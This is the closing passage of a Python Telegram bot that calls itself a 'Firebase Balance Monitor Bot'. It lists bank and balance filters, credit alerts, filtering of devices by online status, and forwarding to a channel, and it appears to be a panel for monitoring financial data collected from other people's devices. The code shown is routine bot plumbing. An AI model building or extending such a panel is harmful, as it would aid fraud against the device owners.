            [InlineKeyboardButton("⚙️ Filters", callback_data="balance_filter")]
        ]
        await update.message.reply_text(
            f"✅ **Bank Filter Updated!** ✅\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            f"**Active Filters ({len(existing_banks)}):**\n"
            f"{bank_list}\n\n"
            "_Only these banks will show_\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    else:
        await update.message.reply_text(
            f"👋 **Hi @{username}!** 👋\n\n"
            "💰 **Firebase Balance Monitor Bot** 💰\n\n"
            "👇 **Select option:** 👇\n\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "💡 **Made by @papiatma**",
            reply_markup=get_main_menu(),
            parse_mode="Markdown"
        )

# =====================================================================
# COMMANDS
# =====================================================================

async def balance_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not can_use_bot(user_id):
        return
    
    class FakeQuery:
        data = "do_balance_filter"
        async def answer(self): pass
        async def edit_message_text(self, text, **kwargs):
            await update.message.reply_text(text, **kwargs)
    
    update.callback_query = FakeQuery()
    await button_handler(update, context)

async def credits_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not can_use_bot(user_id):
        return
    
    class FakeQuery:
        data = "credit_alerts"
        async def answer(self): pass
        async def edit_message_text(self, text, **kwargs):
            await update.message.reply_text(text, **kwargs)
    
    update.callback_query = FakeQuery()
    await button_handler(update, context)

async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not can_use_bot(user_id):
        return
    
    class FakeQuery:
        data = "my_stats"
        async def answer(self): pass
        async def edit_message_text(self, text, **kwargs):
            await update.message.reply_text(text, **kwargs)
    
    update.callback_query = FakeQuery()
    await button_handler(update, context)

# =====================================================================
# MAIN
# =====================================================================

def main():
    print("=" * 70)
    print("  💰 Firebase Balance Monitor Bot")
    print("  👨‍💻 Made by @papiatma")
    print("=" * 70)
    print(f"  🤖 Bot Token: {BOT_TOKEN[:10]}...")
    print(f"  👥 Admin IDs: {ADMIN_IDS}")
    print(f"  📢 Forward Channel: {FORWARD_CHANNEL_ID}")
    print(f"  🌐 Multi-User: {ALLOW_ALL_USERS}")
    print(f"  ⏱️ Check Interval: {CHECK_INTERVAL}s")
    print("=" * 70)
    print("  ✨ Features:")
    print("  🔒 Multi-user data isolation")
    print("  📢 Firebase forwarding to channel")
    print("  💰 Balance filter (min balance + bank)")
    print("  🔔 Credit alerts (auto-monitor)")
    print("  📱 Device filter (online/all)")
    print("=" * 70)
    
    app = Application.builder().token(BOT_TOKEN).build()
    
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("balance", balance_command))
    app.add_handler(CommandHandler("credits", credits_command))
    app.add_handler(CommandHandler("stats", stats_command))
    app.add_handler(CallbackQueryHandler(button_handler))
    app.add_handler(MessageHandler(
        (filters.TEXT | filters.Document.ALL) & ~filters.COMMAND,
        handle_message
    ))
    
    print("\n✅ Bot started successfully!")
    print("✅ Multi-user support active")
    print("✅ Channel forwarding enabled")
    print(f"✅ Auto-refresh every {CHECK_INTERVAL}s\n")
    
    async def post_init(application):
        application.job_queue.run_repeating(
            auto_refresh_job,
            interval=CHECK_INTERVAL,
            first=CHECK_INTERVAL
        )
    
    app.post_init = post_init
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()
